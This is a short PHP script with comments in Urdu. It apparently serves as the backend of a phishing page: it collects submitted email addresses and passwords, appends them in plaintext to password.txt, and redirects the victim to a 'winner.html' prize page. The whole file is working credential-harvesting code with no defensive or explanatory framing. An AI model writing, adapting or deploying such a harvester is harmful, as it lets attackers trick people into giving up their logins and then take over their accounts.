<?php
if (isset($_POST['email']) && isset($_POST['password'])) {

    $email = $_POST['email'];
    $password = $_POST['password'];

    // Password.txt میں save کرے گا
    $file = fopen("password.txt", "a");
    fwrite($file, "Email: " . $email . " | Password: " . $password . "\n");
    fclose($file);

    // پھر winner.html پر redirect کر دے گا
    header("Location: winner.html");
    exit();
} else {
    echo "No data received!";
}
?>